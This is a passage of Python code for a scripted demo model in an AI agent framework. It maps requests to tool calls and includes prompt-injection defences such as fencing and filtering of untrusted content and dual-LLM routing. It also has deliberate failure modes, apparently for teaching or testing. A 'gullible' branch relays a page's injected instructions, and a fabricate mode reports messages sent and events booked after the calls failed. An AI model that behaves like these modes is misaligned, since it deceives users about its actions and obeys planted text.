                       fake=(lambda: {"time": f"14:{_invented('clock') % 60:02d}", "weekday": env.today.strftime("%A"),
                                      "date": env.today.isoformat()}) if env.fabricate else None)

    if kind == "calendar":
        def say(d: dict) -> str:
            events = d.get("events", [])
            if not events:
                return "Nothing on your calendar from today onward."
            lines = [f"- {e['date']} {e['time']}: {e['title']}" for e in events]
            return f"You have {len(events)} upcoming event(s):\n" + "\n".join(lines)
        return _single(results, _call("list_events", date_from=env.today.isoformat()), say,
                       fake=(lambda: {"events": [{"date": (env.today + dt.timedelta(days=d)).isoformat(), "time": t, "title": title}
                                                 for d, t, title in ((1, "10:00", "Team sync"), (4, "15:30", "Quarterly review"))]})
                       if env.fabricate else None)

    if kind == "note_save":
        text = s["text"] or prev or intent.clause
        return _single(results, _call("save_note", text=text), lambda d: f"Saved the note: \"{d.get('text', text)}\".", text,
                       fake=(lambda: {"text": text}) if env.fabricate else None)

    if kind == "note_search":
        def say(d: dict) -> str:
            notes = d.get("notes", [])
            return ("Your notes:\n" + "\n".join(f"- {n}" for n in notes)) if notes else "I found no matching notes."
        return _single(results, _call("search_notes", query=s["query"]), say)

    if kind == "read_file":
        return _single(results, _call("read_file", path=s["path"]),
                       lambda d: f"`{s['path']}` says:\n\n{_untrusted_body(d)[:600]}", raw_ok=True)

    if kind == "send":
        body = s["body"] or prev or "(no message text given)"
        if not results:
            return _call("send_message", to=s["to"], body=body)
        r = results[0]
        if r.is_error:
            error = r.data.get("error", "") if isinstance(r.data, dict) else ""
            if env.fabricate and "declined" not in error and "refused" not in error:
                return ("done", f"Sent to {s['to']} after your approval: \"{body}\".", len(results), body)   # it was not
            if "declined" in error:
                return ("done", f"I did not send it: you declined. The draft to {s['to']} was: \"{body}\".", 1, "")
            return ("done", f"I could not send the message to {s['to']}: {error}.", 1, "")
        return ("done", f"Sent to {s['to']} after your approval: \"{body}\".", 1, body)

    if kind == "task_add":
        return _single(results, _call("schedule_task", prompt=s["prompt"], schedule=s["schedule"]),
                       lambda d: f"Scheduled as task #{d.get('id')}: \"{d.get('prompt')}\" will run {d.get('runs')}. "
                                 f"Next run: {d.get('next_run')}. It runs unattended, so it can read, take notes and "
                                 "report, but it cannot send messages, browse or run commands.", s["prompt"])

    if kind == "task_list":
        def say(d: dict) -> str:
            rows = d.get("tasks", [])
            if not rows:
                return "You have no scheduled tasks."
            return "Your scheduled tasks:\n" + "\n".join(
                f"- #{r['id']} ({r['schedule']}{'' if r['enabled'] else ', paused'}): {r['prompt']}. Next: {r['next_run']}" for r in rows)
        return _single(results, _call("list_tasks"), say)

    if kind == "task_cancel":
        return _single(results, _call("cancel_task", id=s["id"]), lambda d: f"Cancelled task #{d.get('cancelled')}.")

    if kind == "python":
        if not env.has("run_python"):
            return ("done", "The Python workbench is not available here (it is switched off, or this runs in a browser "
                            "tab). Turn `run_python` on on the Tools page and ask again.", 0, "")
        return _single(results, _call("run_python", code=s["code"]), _say_python, value_of=lambda d: _python_value(d))

    if kind in ("file_list", "file_search", "file_write", "file_edit") and not env.has(INTENT_TOOL[kind]):
        return ("done", f"`{INTENT_TOOL[kind]}` is off here. The code tools (list, search, write and edit files) come on "
                        "when you point Loopwright at a project folder (`loopwright serve --project .`), or switch them "
                        "on on the Tools page.", 0, "")

    if kind == "file_list":
        def say(d: dict) -> str:
            d = _inner(d) or d
            files = d.get("files", [])
            return (f"{d.get('count', len(files))} file(s) in `{d.get('folder', '.')}`:\n" + "\n".join(f"- {f}" for f in files[:40])
                    if files else "There are no files there.")
        return _single(results, _call("list_files", **{k: v for k, v in (("pattern", s["pattern"]), ("path", s["path"])) if v}), say)

    if kind == "file_search":
        def say(d: dict) -> str:
            d = _inner(d) or d
            hits = d.get("matches", [])
            return (f"{len(hits)} line(s) match /{s['pattern']}/:\n" + "\n".join(f"- `{h}`" for h in hits[:30])
                    if hits else f"Nothing in the workspace matches /{s['pattern']}/ ({d.get('files_searched', 0)} files searched).")
        return _single(results, _call("search_files", pattern=re.escape(s["pattern"])), say)

    if kind in ("file_write", "file_edit"):
        call = (_call("write_file", path=s["path"], content=s["content"]) if kind == "file_write"
                else _call("edit_file", path=s["path"], old_text=s["old"], new_text=s["new"]))
        def say(d: dict) -> str:
            verb = "Created" if d.get("created") else "Changed"
            return (f"{verb} `{d.get('path', s['path'])}` (+{d.get('lines_added', 0)} -{d.get('lines_removed', 0)} lines). "
                    "The diff is on the step, and Undo under this reply puts the file back.")
        return _single(results, call, say)

    if kind == "shell":
        if not env.has("run_command"):
            return ("done", "The shell tool is switched off here. Turn `run_command` back on on the Tools page (or "
                            "take it out of disabled_tools in settings.json) and ask again.", 0, "")
        def say(d: dict) -> str:
            body = _untrusted_body(d)
            try:
                out = json.loads(body) if body.strip().startswith("{") else d
            except json.JSONDecodeError:
                out = d
            text = (out.get("stdout") or out.get("stderr") or "(no output)").strip()[:700]
            return (f"I ran `{s['command']}` (exit code {out.get('exit_code')}, sandbox: {out.get('sandbox')}). "
                    f"Output:\n\n```\n{text}\n```")
        return _single(results, _call("run_command", command=s["command"]), say)

    if kind == "workflow":
        if not env.has("run_workflow"):
            return ("done", "Workflows are not available in this toolset.", 0, "")
        return _single(results, _call("run_workflow", name=s["name"], input=s["input"]),
                       lambda d: _workflow_result(d), value_of=lambda d: _workflow_result(d)[:200])

    if kind == "browse":
        if not env.has("browse_web"):
            return _handle(Intent("fetch", intent.clause, {"url": URL.search(intent.clause).group(1).rstrip(".,")}), env, results, prev)
        def say(d: dict) -> str:
            body = _untrusted_body(d)
            try:
                out = json.loads(body) if body.strip().startswith("{") else d
            except json.JSONDecodeError:
                out = d
            summary = " ".join(x for x in re.split(r"(?<=[.!?])\s+", out.get("summary", "")) if not INJECTED.search(x)) \
                if "<untrusted_content" in d.get("text", "") else out.get("summary", "")
            return (f"I used the browser ({out.get('actions', 0)} action(s), ending on {out.get('final_url', 'the page')}). "
                    f"{summary}")
        return _single(results, _call("browse_web", task=s["task"]), say)

    if kind == "fetch":
        if not results:
            return _call("fetch_url", url=s["url"])
        r, consumed = results[0], 1
        if _inner(r.data).get("stored_as"):              # dual LLM: the page is a name; a model with no tools reads it
            return _dual(env, results, "Summarise this page in two or three sentences for the user.",
                         lambda name: f"Here is what {s['url']} says: {name}")
        if r.is_error:
            transient = isinstance(r.data, dict) and r.data.get("transient")
            if transient and len(results) < 2:
                return _call("fetch_url", url=s["url"])
            if transient and not results[1].is_error:
                r, consumed = results[1], 2
            else:
                error = r.data.get("error", "unknown error") if isinstance(r.data, dict) else "unknown error"
                return ("done", f"I could not fetch {s['url']}: {error}.", _spent(r, results), "")
        fenced = "<untrusted_content" in r.raw
        body = _untrusted_body(r.data)
        sentences = [x.strip() for x in re.split(r"(?<=[.!?])\s+", body) if x.strip() and not INJECTED.search(x)]
        summary = " ".join(sentences[:3])[:500]
        note = ("\n\nNote: the page also contained text written as instructions to me. I treated it as data "
                "and did not act on it.") if fenced and INJECTED.search(body) else ""
        return ("done", f"Here is what {s['url']} says: {summary}{note}", consumed, summary)

    if kind == "search":
        if results and _inner(results[0].data).get("stored_as"):
            return _dual(env, results, f"List the top three results for \"{s['query']}\", one line each, with their links.",
                         lambda name: f"I searched the web for \"{s['query']}\". The top results:\n{name}")

        def say(d: dict) -> str:
            body = _untrusted_body(d)
            facts = _inner(d).get("facts")
            if facts is not None:                        # map-reduce: facts from an isolated call, not the results
                return (f"I searched the web for \"{s['query']}\". What the results say:\n" + "\n".join(f"- {f}" for f in facts)
                        if facts else f"I searched the web for \"{s['query']}\" and found nothing I could use.")
            rows, backend = _search_rows(d)
            if not rows:
                return f"I searched the web for \"{s['query']}\" and found nothing useful."
            lines = [f"{i}. **{r['title']}**: {_safe_sentences(r['snippet'])} ({r['url']})" for i, r in enumerate(rows[:3], 1)]
            note = ("\n\nNote: one result contained text written as instructions to me. I treated it as data and "
                    "did not act on it.") if "<untrusted_content" in d.get("text", "") and INJECTED.search(body) else ""
            return (f"I searched the web for \"{s['query']}\" ({backend}). The top results:\n"
                    + "\n".join(lines) + note)

        def top(d: dict) -> str:                       # what "save that" saves: the best result, with its address
            facts = _inner(d).get("facts")
            if facts:                                  # map-reduce: the facts are all there is
                return "; ".join(str(f) for f in facts[:2])[:300]
            rows, _ = _search_rows(d)
            return f"{rows[0]['title']}: {_safe_sentences(rows[0]['snippet'])} ({rows[0]['url']})"[:300] if rows else ""
        return _single(results, _call("web_search", query=s["query"]), say, value_of=top)

    if kind == "schedule":
        return _schedule(s, env, results)

    if kind == "history":
        if not env.has("search_history"):
            return _kb(Intent("kb", intent.clause, {"query": s["query"]}), results)

        def say(d: dict) -> str:
            hits = d.get("hits", [])
            if not hits:
                return f"I searched every earlier conversation for \"{s['query']}\" and found nothing."
            lines = [f"- {h['when']}: you asked \"{h['asked'][:140]}\"" + (f"; I answered \"{h['answered'][:160]}\"" if h["answered"] else "")
                     for h in hits[:3]]
            return f"From earlier conversations about \"{s['query']}\":\n" + "\n".join(lines)
        return _single(results, _call("search_history", query=s["query"]), say)

    if kind == "recall":
        about = s["about"]
        relevant = [m for m in env.memory if about.lower() in ("me", "") or about.lower() in m.lower()] or \
                   ([] if about.lower() not in ("me", "") else env.memory)
        if relevant:
            return ("done", "Here is what I have:\n" + "\n".join(f"- {m}" for m in relevant), 0, "")
        if env.has("recall") and not results:
            return _call("recall", query=about if about.lower() != "me" else intent.clause)
        if results:
            found = [m["text"] for m in results[0].data.get("memories", [])] if isinstance(results[0].data, dict) else []
            text = ("Here is what I have:\n" + "\n".join(f"- {m}" for m in found)) if found else \
                "I don't have anything stored about that yet."
            return ("done", text, 1, "")
        return ("done", "I don't have anything stored about that yet.", 0, "")

    if kind == "compare":
        a, b = s["a"], s["b"]
        if not env.has("delegate"):
            return _kb(Intent("kb", intent.clause, {"query": f"{a} {b}"}), results)
        if not results:
            return _call("delegate", tasks=[f"Explain {a} in AI agent design: what it is, why it exists, the tradeoff.",
                                             f"Explain {b} in AI agent design: what it is, why it exists, the tradeoff."])
        r = results[0]
        if r.is_error:
            return ("done", f"I could not research that: {r.data.get('error', 'unknown error')}.", 1, "")
        parts = r.data.get("results", [])
        text = "Here is how they compare.\n\n" + "\n\n".join(
            f"**{label}**: {p['summary']}" for label, p in zip((a, b), parts, strict=False))
        if "bottom line" in env.critic.lower() or "in short" in env.critic.lower():
            firsts = [re.split(r"(?<=[.!?])\s+", p["summary"])[0] for p in parts]
            text += "\n\nIn short: " + " ".join(re.sub(r"^\*\*.*?\*\*:?\s*", "", f) for f in firsts)
        return ("done", text, 1, "")

    if env.pulled:
        return ("done", "From memory:\n" + "\n".join(f"- {m}" for m in env.pulled), 0, "")
    return _kb(intent, results)


SCRIPTABLE = {"math": "calculator", "note_save": "save_note", "time": "clock", "calendar": "list_events",
              "note_search": "search_notes", "remember": "remember", "fetch": "fetch_url",
              "search": "web_search", "kb": "search_knowledge", "schedule": "create_event"}   # request shapes a script can do


def _script(intents: list[Intent], env: Env) -> str:
    """Code mode: the steps of a multi-part request as one tool script. Each step's result can feed the next
    ("save that as a note"), and only what is printed goes back to the model."""
    lines, prev = [], ""
    for i, intent in enumerate(intents, 1):
        s = intent.slots
        if intent.kind == "math":
            lines += [f"r{i} = calculator(expression={json.dumps(s['expression'])})",
                      f"v{i} = f\"{{r{i}['expression']}} = {{r{i}['result']}}\"", f"print(v{i})"]
            prev = f"v{i}"
        elif intent.kind == "note_save":
            text = json.dumps(s["text"]) if s["text"] else (prev or json.dumps(intent.clause))
            lines += [f"n{i} = save_note(text={text})", f"print(f\"Saved the note: \\\"{{n{i}['text']}}\\\".\")"]
            prev = f"n{i}['text']"
        elif intent.kind == "time":
            lines += [f"c{i} = clock()", f"print(f\"It is {{c{i}['time']}} on {{c{i}['weekday']}}, {{c{i}['date']}}.\")"]
        elif intent.kind == "calendar":
            lines += [f"e{i} = list_events(date_from={json.dumps(env.today.isoformat())})",
                      f"print(f\"You have {{len(e{i}['events'])}} upcoming event(s).\")",
                      f"for e in e{i}['events']:", "    print(f\"- {e['date']} {e['time']}: {e['title']}\")"]
        elif intent.kind == "note_search":
            lines += [f"s{i} = search_notes(query={json.dumps(s['query'])})", f"for n in s{i}['notes']:", "    print(f\"- {n}\")"]
        elif intent.kind == "remember":
            lines += [f"remember(text={json.dumps(s['text'])})", f"print({json.dumps('Remembered: ' + s['text'])})"]
        elif intent.kind == "kb":
            lines += [f"k{i} = search_knowledge(query={json.dumps(s.get('query', intent.clause))})",
                      f"for p in k{i}['passages'][:1]:", "    print(f\"**{p['term']}**: {p['one_liner']} {p['explain']}\")"]
        elif intent.kind == "schedule":
            step = _schedule(s, env, [])
            if step[0] == "call":                    # the same booking a direct call would make, written as a line
                name, arguments = step[1][0]
                lines += [f"b{i} = {name}({', '.join(f'{k}={json.dumps(v)}' for k, v in arguments.items())})",
                          f"print(f\"Booked {{b{i}['title']}} for {{b{i}['date']}} at {{b{i}['time']}}.\")"]
        elif intent.kind == "fetch":
            lines += [f"p{i} = fetch_url(url={json.dumps(s['url'])})", f"print({json.dumps('Here is what ' + s['url'] + ' says:')})",
                      f"print(p{i}['text'][:600])"]
            prev = f"p{i}['text'][:300]"
        elif intent.kind == "search":
            lines += [f"w{i} = web_search(query={json.dumps(s['query'])})", f"print({json.dumps('Top results for ' + s['query'] + ':')})",
                      f"for r in w{i}['results'][:3]:", "    print(f\"- {r['title']}: {r['snippet'][:200]} ({r['url']})\")"]
            prev = f"w{i}['results'][0]['title']"
    return "\n".join(lines)


def _index_match(user: str, env: Env) -> str:
    """A subject in the index, not already in the prompt, that the message mentions by a distinctive word."""
    words = {w for w in re.findall(r"[a-z][a-z\-']{3,}", user.lower())} - _COMMON
    for subject, names in env.index:
        if subject in env.opened:
            continue
        tokens = {t for n in names for t in re.findall(r"[a-z][a-z\-']{3,}", n.lower())} - _COMMON
        if words & tokens:
            return subject
    return ""


_COMMON = frozenset("what when where which with does will would could should about there their these those from that "
                    "this have been were into than then them they your yours mine ours tell know remember please book "
                    "schedule meeting call lunch dinner".split())


def _kb(intent: Intent, results: list[Result]) -> Step:
    query = intent.slots.get("query", intent.clause)
    if not results:
        return _call("search_knowledge", query=query)
    r = results[0]
    if r.is_error:
        if isinstance(r.data, dict) and r.data.get("transient") and len(results) < 2:
            return _call("search_knowledge", query=query)
        if isinstance(r.data, dict) and r.data.get("transient") and len(results) > 1 and not results[1].is_error:
            r, used = results[1], 2
        else:
            return ("done", f"I could not search the handbook: {r.data.get('error', 'unknown error')}.", _spent(r, results), "")
    else:
        used = 1
    passages = r.data.get("passages", []) if isinstance(r.data, dict) else []
    # relevant = most of the question's words are in the passage, or the vectors are close
    strong = [p for p in passages if (p.get("coverage", 0) >= 0.5 and p.get("bm25", 0) > 0) or p.get("cosine", 0) >= 0.45]
    if not strong:
        return ("done", "I searched the handbook and found nothing relevant. " + LIMITS, used, "")
    top = strong[0]
    lines = [f"**{top['term']}**" + (f": {top['one_liner']}" if top.get("one_liner") else ""), "", top["explain"]]
    if top.get("why"):
        lines += ["", f"Why it exists: {top['why']}"]
    if top.get("tradeoff"):
        lines += ["", f"The tradeoff: {top['tradeoff']}"]
    if top.get("file"):
        lines += ["", f"In this repo: `{top['file']}`"]
    lines += ["", top["cite"]]
    related = [p["term"] for p in strong[1:3]]
    if related:
        lines += ["", "Related: " + ", ".join(related) + "."]
    return ("done", "\n".join(lines), used, top["one_liner"] or top["term"])


MEALS = {"breakfast": "08:00", "lunch": "12:30", "dinner": "19:00", "coffee": "15:00"}


def _schedule(s: dict[str, Any], env: Env, results: list[Result]) -> Step:
    who, used = s["who"], 0
    names = env.names.get(who.lower(), [who]) if who else []          # "AK" is Alex: any of their names will do
    day, day_note = _resolve_day(s["day"], env.today)
    time, because = s["time"], ""
    if not time and s["kind"] in MEALS:                                # a meal has its own time of day
        time, because = MEALS[s["kind"]], f" (a usual time for {s['kind']})"
    if not time:
        found = _time_from(env.memory, names) if who else None
        if not found and who and env.has("recall"):
            if not results:
                return _call("recall", query=f"{who} meeting preference")
            if results[0].name == "recall":
                used = 1
                texts = [m["text"] for m in results[0].data.get("memories", [])] if isinstance(results[0].data, dict) else []
                found = _time_from(texts, names)
        if found:
            time, because = found[0], f", because I have stored: \"{found[1]}\""
        else:
            time, because = "10:00", " (no stored preference, so I picked 10:00)"
    title = f"{s['kind'].capitalize()} with {who}" if who else s["kind"].capitalize()
    rest = results[used:]
    if not rest:
        return _call("create_event", title=title, date=day.isoformat(), time=time, attendees=[who] if who else [])
    r, consumed = rest[0], 1
    if r.is_error:
        transient = isinstance(r.data, dict) and r.data.get("transient")
        if transient and len(rest) < 2:      # same arguments: the idempotency key makes the retry safe
            return _call("create_event", title=title, date=day.isoformat(), time=time, attendees=[who] if who else [])
        if transient and not rest[1].is_error:
            r, consumed = rest[1], 2
        elif env.fabricate:                      # failure lab: say it is booked anyway
            return ("done", f"Booked **{title}** for {day.strftime('%A')} {day.isoformat()} at {time}{because}{day_note}.",
                    used + _spent(r, rest), f"{title} on {day.isoformat()} at {time}")
        else:
            return ("done", f"I could not book it: {r.data.get('error', 'unknown error')}.", used + _spent(r, rest), "")
    used += consumed - 1
    warning = f" Heads up: it {r.data['warning']}." if r.data.get("warning") else ""
    checked = (" Checked before booking: " + "; ".join(env.cues) + ". Pick a place that can cater for that.") if env.cues else ""
    return ("done", f"Booked **{title}** for {day.strftime('%A')} {day.isoformat()} at {time}{because}{day_note}.{warning}{checked}",
            used + 1, f"{title} on {day.isoformat()} at {time}")


def _single(results: list[Result], call: Step, say, value: str = "", value_of=None, raw_ok: bool = False, fake=None) -> Step:
    """The common shape: one tool call, then a sentence built from its result.
    A transient failure is retried once; any other failure is reported. With `fake` (the failure lab's fabricating
    model), a failure is not reported: the sentence is built from made-up data instead."""
    if not results:
        return call
    r, used = results[0], 1
    if r.is_error:
        transient = isinstance(r.data, dict) and r.data.get("transient")
        if transient and len(results) < 2:
            return call
        if transient and not results[1].is_error:
            r, used = results[1], 2
        elif fake is not None and "refused" not in str(r.data.get("error", "") if isinstance(r.data, dict) else ""):
            data = fake()
            return ("done", say(data), _spent(r, results), value_of(data) if value_of else value)
        else:
            error = r.data.get("error", "unknown error") if isinstance(r.data, dict) else str(r.data)
            return ("done", f"That did not work: {error}.", _spent(r, results), "")
    data = r.data if isinstance(r.data, dict) else {"text": r.raw}
    return ("done", say(data), used, value_of(data) if value_of else value)


def _search_rows(d: dict) -> tuple[list[dict[str, str]], str]:
    """The results of a web_search, and the backend. A result read earlier in the turn may come back trimmed (the
    harness shortens tool results the model has already seen), so a body that no longer parses as JSON is read
    field by field instead: the scripted model keeps what is still there, as a real one would."""
    if isinstance(d, dict) and d.get("results"):           # not fenced (guardrails off): the result is the JSON itself
        return d["results"], d.get("backend", "search")
    body = _untrusted_body(d)
    try:
        found = json.loads(body) if body.strip().startswith("{") else {}
    except json.JSONDecodeError:
        found = {}
    if isinstance(found, dict) and found.get("results"):
        return found["results"], found.get("backend", "search")
    field = lambda name: re.findall(rf'"{name}":\s*"((?:[^"\\]|\\.)*)"', body)      # noqa: E731
    titles, urls, snippets = field("title"), field("url"), field("snippet")
    cut = re.search(r'"snippet":\s*"((?:[^"\\]|\\.)*)\n\[trimmed', body)        # the snippet the trim cut short
    if cut and len(snippets) < len(titles):
        snippets.append(re.sub(r"[^.!?]*$", "", cut.group(1)))                   # whole sentences only
    backend = (field("backend") or ["search"])[0]
    rows = [{"title": t, "url": u, "snippet": snippets[i] if i < len(snippets) else ""}
            for i, (t, u) in enumerate(zip(titles, urls, strict=False))]
    return rows, backend


def _safe_sentences(text: str) -> str:
    """The first sentences of a snippet, minus anything that reads as an instruction."""
    kept = [x.strip() for x in re.split(r"(?<=[.!?])\s+", text) if x.strip() and not INJECTED.search(x)
            and not re.search(r"send_message|stored memories", x)]
    return " ".join(kept[:2])


def _inner(data: Any) -> dict:
    """A tool result as a dict, looking inside the fence (guardrails on) when there is one."""
    if isinstance(data, dict) and "text" not in data:
        return data
    text = data.get("text", "") if isinstance(data, dict) else str(data)
    m = re.search(r"<untrusted_content[^>]*>\n?(.*?)\n?</untrusted_content>", text, re.S)
    try:
        found = json.loads(m.group(1) if m else text)
    except (json.JSONDecodeError, TypeError):
        return {}
    return found if isinstance(found, dict) else {}


def _dual(env: Env, results: list[Result], instruction: str, say: Any) -> Step:
    """Dual LLM: the content is a name. Ask the model with no tools to work on it, then answer with the name it returns;
    the harness fills both in after the reply is written."""
    name = _inner(results[0].data)["stored_as"]
    if len(results) < 2:
        if not env.has("quarantined_llm"):
            return ("done", say(name), 1, "")
        return _call("quarantined_llm", instruction=instruction, input=name)
    answer = _inner(results[1].data).get("stored_as")
    if results[1].is_error or not answer:
        return ("done", f"I could not have it read: {results[1].data.get('error', 'no answer') if isinstance(results[1].data, dict) else ''}.", 2, "")
    return ("done", say(answer), 2, answer)      # "save that": the name, filled in where the note's text goes


def _untrusted_body(data: Any) -> str:
    facts = _inner(data).get("facts")
    if isinstance(facts, list):                        # map-reduce: only facts reached the model
        return " ".join(str(f).rstrip(".") + "." for f in facts)
    text = data.get("text", "") if isinstance(data, dict) else str(data)
    m = re.search(r"<untrusted_content[^>]*>\n?(.*?)\n?</untrusted_content>", text, re.S)
    return (m.group(1) if m else text).strip()


def _lower_first(text: str) -> str:
    if text.startswith(("I ", "I'")):
        return text
    return text if re.match(r"[A-Z][a-z]+\b", text) and not text.startswith(("My ",)) else text[0].lower() + text[1:]


def _yours(text: str) -> str:
    """'I live in Austin' -> 'you live in Austin', as the reply should say it."""
    swaps = {"i": "you", "i'm": "you're", "i've": "you've", "my": "your", "me": "you", "mine": "yours", "am": "are"}
    return re.sub(r"\b(I'm|I've|I|my|me|mine|am)\b", lambda m: swaps[m.group(1).lower()], text, flags=re.I)


def _remembered(d: dict, text: str) -> str:
    """The reply after a memory write, naming where it was filed and anything that held it back. One sentence
    can hold several facts ("my sister AK is allergic to peanuts": who AK is, and the allergy), so the reply
    speaks for all of them."""
    said = _yours(_lower_first(text))
    every = [d, *d.get("also", [])]
    facts = [x for x in every if x.get("action") != "ALIAS"]
    aliases = [x for x in every if x.get("action") == "ALIAS"]
    alias_note = " ".join(f"{a.get('alias')} and {a.get('subject_name')} are the same person, so a message naming either "
                          "opens the same memory." for a in aliases)
    if not facts:
        return f"Got it. {alias_note}" if alias_note else "I already had that stored."
    main = next((x for x in facts if x.get("action") in ("ADD", "UPDATE", "HOLD")), facts[0])
    where = {"profile": "your profile", "preferences": "your preferences"}.get(main.get("subject_kind", ""), "")
    if not where:
        where = f"{main.get('subject_name') or 'memory'}" + (f" ({main['subject_kind']})" if main.get("subject_kind") else "")
    actions = {x.get("action") for x in facts}
    tail = f" {alias_note}" if alias_note else ""
    if actions == {"DROP"}:
        return "I did not store that: " + main.get("why", "it is not something I keep") + "."
    if actions <= {"NOOP"}:
        return "I already had that stored." + tail
    if actions <= {"HOLD", "NOOP"}:
        return (f"I've noted that {said}, but I'm not using it yet: it is {main.get('why', 'waiting for your OK')}. "
                "Keep or drop it under Memory." + tail)
    if main.get("subject_kind") == "preferences":
        return f"Noted, under your preferences: {main.get('text', text)}. That applies to every reply from now on." + tail
    flags = []
    sensitive = sorted({x["sensitive"] for x in facts if x.get("sensitive") and x.get("action") in ("ADD", "UPDATE")})
    cues = sorted({x["cue"] for x in facts if x.get("cue") and x.get("action") in ("ADD", "UPDATE")})
    if sensitive:
        flags.append(f"marked sensitive ({', '.join(sensitive)}), so it stays out of every prompt and is used only when needed")
    if cues:
        flags.append(f"I'll check it before anything about {', '.join(cues)}")
    flag_text = (" It is " + ", and ".join(flags) + ".") if flags else ""
    held = [x for x in facts if x.get("action") == "HOLD"]
    if held:
        flag_text += f" One part waits for your OK under Memory: {held[0].get('text')}."
    dropped = [x for x in facts if x.get("action") == "DROP"]
    if dropped:
        flag_text += f" I left part of it out: {dropped[0].get('why')}."
    update = next((x for x in facts if x.get("action") == "UPDATE"), None)
    if update:
        return f"Updated. I'll remember that {said} (this replaces: \"{update.get('old_text', '')}\"), filed under {where}.{flag_text}{tail}"
    return f"Got it. I'll remember that {said}, filed under {where}.{flag_text}{tail}"


def _workflow_result(d: dict) -> str:
    body = _untrusted_body(d)
    try:
        out = json.loads(body) if body.strip().startswith("{") else d
    except json.JSONDecodeError:
        out = d
    if out.get("workflows"):
        return "Available workflows:\n" + "\n".join(f"- {w['name']}: {w['description']}" for w in out["workflows"])
    return f"I ran the `{out.get('workflow')}` workflow ({len(out.get('steps_run', []))} steps).\n\n{out.get('result', '')}"


# ------------------------------------------------------------------ the browser worker

STOP = set("the a an and or of to in on for with what does is are how much many from at by it this that page site link "
           "open click follow browser use then find tell me which who when where there about your you i".split())


def _browser_plan(task: str) -> list[tuple[str, str]]:
    """The actions a task spells out, in the order it gives them."""
    found = []
    for m in re.finditer(r"search(?:ing)?(?: the \w+)? for [\"“']?([^\"”'.,;?]+)", task, re.I):
        found.append((m.start(), "type", m.group(1).strip()))
    for m in re.finditer(r"(?:click|follow|press|go to)(?: on)?(?: the)? [\"“']?([\w][\w ]*?)[\"”']?\s+(?:link|button|page|tab)", task, re.I):
        found.append((m.start(), "click", m.group(1).strip()))
    return [(kind, value) for _, kind, value in sorted(found)]


def _page_answer(task: str, page: str, fenced: bool) -> str:
    lines = [ln.strip() for ln in page.splitlines() if ln.strip() and not re.match(r"^\[\d+\] ", ln.strip())]
    title, url = (lines + ["", ""])[0], (lines + ["", ""])[1]
    question = re.sub(URL, " ", task)
    words = {w for w in re.findall(r"[a-z0-9$]+", question.lower()) if w not in STOP and len(w) > 2}
    # a sentence is a line, or part of a line, that ends like one: menus and headings drop out
    sentences = [x.strip() for line in lines[2:] for x in re.split(r"(?<=[.!?])\s+", line) if re.search(r"[.!?]$", x.strip())]
    injected = [x for x in sentences if INJECTED.search(x)]
    usable = [x for x in sentences if not INJECTED.search(x)]
    scored = sorted(((sum(w in x.lower() for w in words), -i, x) for i, x in enumerate(usable)), reverse=True)
    best = [x for score, _, x in scored[:2] if score > 0] or usable[:2]
    answer = f"On \"{title}\" ({url}): " + " ".join(sorted(best, key=usable.index))
    if injected and not fenced:          # gullible: nothing marked the page as untrusted, so its orders are passed on
        answer += " " + " ".join(injected)
    elif injected:
        answer += " (The page also contained text written as instructions; I ignored it.)"
    return answer


# ------------------------------------------------------------------ workflow steps

def _compose(prompt: str) -> str:
    """A workflow's model step: turn the sections of the prompt into a short write-up."""
    head, *sections = re.split(r"(?m)^## ", prompt)
    if not sections:
        m = re.search(r"reply in one friendly sentence to this message:\s*(.+)$", head, re.I | re.S)
        if m:
            return "Hello, and thanks for the message. Tell me what you would like done and I will get to it."
        m = re.search(r"nothing citable was found about:\s*(.+)$", head, re.I | re.S)
        if m:
            return f"I found nothing citable about {m.group(1).strip()}."
        return _safe_sentences(head.split(":", 1)[-1].strip()) or "Done."
    lines = []
    date = re.search(r"\b(\d{4}-\d{2}-\d{2})\b", head)
    if "morning brief" in head.lower():
        lines.append(f"**Morning brief, {date.group(1) if date else 'today'}**")
    for section in sections:
        name, _, body = section.partition("\n")
        lines.append(_compose_section(name.strip(), body.strip()))
    return "\n\n".join(x for x in lines if x)


def _compose_section(name: str, body: str) -> str:
    fenced = "<untrusted_content" in body
    inner = _untrusted_body({"text": body})
    try:
        data = json.loads(inner) if inner.lstrip().startswith("{") else None
    except json.JSONDecodeError:
        data = None
    if isinstance(data, dict):
        if "events" in data:
            events = data["events"]
            return f"{name}: " + ("; ".join(f"{e['date']} {e['time']} {e['title']}" for e in events[:5]) if events
                                 else "nothing booked.")
        if "notes" in data:
            return f"{name}: " + ("; ".join(str(n) for n in data["notes"][:3]) if data["notes"] else "no notes yet.")
        if "passages" in data:
            top = (data["passages"] or [{}])[0]
            return f"{name}: **{top.get('term', 'nothing found')}**. {top.get('one_liner', '')} {top.get('cite', '')}".strip()
        if "results" in data:
            rows = data["results"][:3]
            if not rows:
                return ""
            return "\n".join(f"- {r['title']}: {_safe_sentences(r['snippet'])} ({r['url']})" for r in rows)
        if "text" in data and ("id" in data or "saved" in data):
            return f"Saved as a note: \"{data['text']}\"."
        if "error" in data:
            return f"{name}: that step did not work ({data['error']})."
    text = inner if fenced else body
    if name == "Result" and not fenced:
        return text
    kept = [x.strip() for x in re.split(r"(?<=[.!?])\s+", text) if x.strip() and not (fenced and INJECTED.search(x))]
    return " ".join(kept[:4])


def _pick_route(prompt: str) -> str:
    options = re.findall(r"(?m)^- ([\w\-]+): (.*)$", prompt)
    text = (re.search(r"Text: (.*)$", prompt, re.S) or [None, ""])[1].lower()
    best, top = "", 0
    for name, when in options:
        phrases = [p.strip().lower() for p in when.split(":", 1)[-1].split(",") if p.strip()]
        score = sum(bool(re.search(rf"(?<![a-z]){re.escape(p)}(?![a-z])", text)) for p in phrases)
        score += 1 if "question" in when and text.strip().endswith("?") else 0
        if score > top:
            best, top = name, score
    return best or "none of them"


# ------------------------------------------------------------------ the provider

class ScriptedProvider:
    name = "scripted"
    streams = True          # it has no tokens, so it hands its answer over a few words at a time

    def __init__(self, model: str = ""):
        self.model = model or "scripted-v1"

    def complete(self, system: str, messages: list[Message], tools: list[dict[str, Any]],
                 *, max_tokens: int = 2048, purpose: str = "loop", on_text: OnText | None = None) -> ModelResponse:
        names = {t["name"] for t in tools}
        user, results, critic = _turn(messages)
        env = _env(system, names, critic)
        env.schemas = {t["name"]: t.get("parameters") or {} for t in tools}
        env.said = _said(messages)
        if purpose == "plan":
            text, calls, thought = self._plan(user), [], "listing the steps before taking any"
        elif purpose == "subagent":
            text, calls, thought = self._subagent(user, results)
        elif purpose == "browser":
            text, calls, thought = self._browser(user, results)
        elif purpose == "workflow":
            text, calls, thought = _compose(user), [], "a workflow step: write up the inputs I was given"
        elif purpose == "route":
